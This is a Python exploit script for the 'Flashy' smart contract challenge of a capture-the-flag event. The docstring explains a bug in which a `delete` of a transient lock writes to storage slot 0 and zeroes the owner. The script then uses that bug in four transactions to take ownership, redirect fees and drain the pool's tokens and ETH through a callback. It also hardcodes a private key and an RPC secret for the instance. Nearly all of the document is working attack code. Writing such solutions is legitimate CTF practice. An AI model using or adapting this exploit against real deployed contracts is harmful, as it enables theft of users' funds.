#!/usr/bin/env python3
"""
Flashy CTF Exploit - Multi-transaction approach

The key bug: _remove() uses `delete _locked` which compiles to SSTORE instead of TSTORE.
This means:
1. Every nonReentrant function call zeros out storage slot 0 (owner) via SSTORE
2. _locked (transient) is never actually cleared, staying at 1 for the rest of the TX

Exploit:
TX1: Call fallback() -> zeros owner, _locked stays 1 (cleared next tx)
TX2: buyowner -> isOwner=true (owner==0), set feeRecipient=exploit, owner zeroed again
TX3: Force ETH + buyowner -> ETH callback to exploit -> withdraw all during callback
TX4: Transfer tokens to player
"""

from web3 import Web3
import json, subprocess, sys, os

# Instance details
SECRET = "a2fc8146a8e0f2d326b2e5840b925c5ee4f31803c8c18aac"
RPC = f"http://web3.midnightflag.fr:13337/rpc/{SECRET}"
KEY = "0x1d0a40e3de9240689fc3a19e1ab13266be0b6bb894b2479bde95e40fb673ddd7"
FLASHLOAN = "0x32ab545C79ff5D58Bb7dc5602A07D2c7fEc6AE48"
TOKEN = "0x760fe44D48D39A177f48406b978ea7912F7d5446"
SETUP = "0xae4E9Cbb822f5A6B81AA94749D9cA0169211Df4A"

w3 = Web3(Web3.HTTPProvider(RPC))
acct = w3.eth.account.from_key(KEY)
chain_id = w3.eth.chain_id

def send_tx(to, data=b'', value=0, gas=500000):
    nonce = w3.eth.get_transaction_count(acct.address)
    tx = {
        'from': acct.address,
        'to': Web3.to_checksum_address(to) if to else None,
        'data': data,
        'value': value,
        'nonce': nonce,
        'gas': gas,
        'gasPrice': w3.to_wei(1, 'gwei'),
        'chainId': chain_id,
    }
    signed = acct.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    return receipt

def deploy_contract(bytecode, value=0, gas=2000000):
    nonce = w3.eth.get_transaction_count(acct.address)
    tx = {
        'from': acct.address,
        'data': bytecode,
        'value': value,
        'nonce': nonce,
        'gas': gas,
        'gasPrice': w3.to_wei(1, 'gwei'),
        'chainId': chain_id,
    }
    signed = acct.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    return receipt

def check_state():
    token_abi = [{"inputs":[{"name":"a","type":"address"}],"name":"balanceOf","outputs":[{"name":"","type":"uint256"}],"stateMutability":"view","type":"function"}]
    tok = w3.eth.contract(address=Web3.to_checksum_address(TOKEN), abi=token_abi)

    fl_abi = [
        {"inputs":[],"name":"owner","outputs":[{"name":"","type":"address"}],"stateMutability":"view","type":"function"},
        {"inputs":[],"name":"feeRecipient","outputs":[{"name":"","type":"address"}],"stateMutability":"view","type":"function"},
    ]
    fl = w3.eth.contract(address=Web3.to_checksum_address(FLASHLOAN), abi=fl_abi)

    setup_abi = [{"inputs":[],"name":"isSolved","outputs":[{"name":"","type":"bool"}],"stateMutability":"view","type":"function"}]
    setup = w3.eth.contract(address=Web3.to_checksum_address(SETUP), abi=setup_abi)

    print(f"  Owner: {fl.functions.owner().call()}")
    print(f"  FeeRecipient: {fl.functions.feeRecipient().call()}")
    print(f"  Player tokens: {tok.functions.balanceOf(acct.address).call()}")
    print(f"  Pool tokens: {tok.functions.balanceOf(Web3.to_checksum_address(FLASHLOAN)).call()}")
    print(f"  Flashloan ETH: {w3.eth.get_balance(Web3.to_checksum_address(FLASHLOAN))}")
    print(f"  isSolved: {setup.functions.isSolved().call()}")

print(f"=== Flashy Exploit ===")
print(f"Player: {acct.address}, ETH: {w3.eth.get_balance(acct.address)}")
print("\n--- Initial State ---")
check_state()

# Get exploit bytecode and ABI
os.chdir("/home/kali/CTF/midnightctf2026/web3/flashy/exploit")
bytecode = subprocess.run(["forge", "inspect", "src/Exploit.sol:Exploit", "bytecode"],
                         capture_output=True, text=True).stdout.strip()
abi_json = subprocess.run(["forge", "inspect", "src/Exploit.sol:Exploit", "abi", "--json"],
                         capture_output=True, text=True).stdout.strip()
abi = json.loads(abi_json)

# Encode constructor args
args = Web3.to_bytes(hexstr=FLASHLOAN).rjust(32, b'\0') + Web3.to_bytes(hexstr=TOKEN).rjust(32, b'\0')
deploy_data = bytes.fromhex(bytecode[2:]) + args

# Deploy exploit with 1 ETH (for force-send)
print("\n--- Deploying Exploit ---")
receipt = deploy_contract(deploy_data, value=w3.to_wei(10, 'finney'))  # 0.01 ETH
exploit_addr = receipt['contractAddress']
print(f"Exploit at: {exploit_addr}, status: {receipt['status']}")

if receipt['status'] == 0:
    print("Deploy FAILED!")
    sys.exit(1)

exploit = w3.eth.contract(address=exploit_addr, abi=abi)

# Step 1: Zero out owner via fallback
print("\n--- Step 1: Zero owner via fallback ---")
receipt = send_tx(FLASHLOAN, data=bytes.fromhex("deadbeef"))
print(f"Status: {receipt['status']}, Gas: {receipt['gasUsed']}")
check_state()

# Step 2: Change feeRecipient to exploit
print("\n--- Step 2: Change feeRecipient ---")
tx_data = exploit.functions.step2_changeFeeRecipient().build_transaction({
    'from': acct.address, 'nonce': 0, 'gas': 500000, 'gasPrice': 0, 'chainId': chain_id
})['data']
receipt = send_tx(exploit_addr, data=bytes.fromhex(tx_data[2:]), gas=500000)
print(f"Status: {receipt['status']}, Gas: {receipt['gasUsed']}")
check_state()

# Step 3: Force ETH + drain
print("\n--- Step 3: Force ETH + drain via callback ---")
tx_data = exploit.functions.step3_drain().build_transaction({
    'from': acct.address, 'nonce': 0, 'gas': 500000, 'gasPrice': 0, 'chainId': chain_id
})['data']
receipt = send_tx(exploit_addr, data=bytes.fromhex(tx_data[2:]), gas=1000000)
print(f"Status: {receipt['status']}, Gas: {receipt['gasUsed']}")
check_state()

# Step 4: Send tokens to player
print("\n--- Step 4: Send tokens to player ---")
tx_data = exploit.functions.step4_sendToPlayer().build_transaction({
    'from': acct.address, 'nonce': 0, 'gas': 500000, 'gasPrice': 0, 'chainId': chain_id
})['data']
receipt = send_tx(exploit_addr, data=bytes.fromhex(tx_data[2:]), gas=500000)
print(f"Status: {receipt['status']}, Gas: {receipt['gasUsed']}")
check_state()
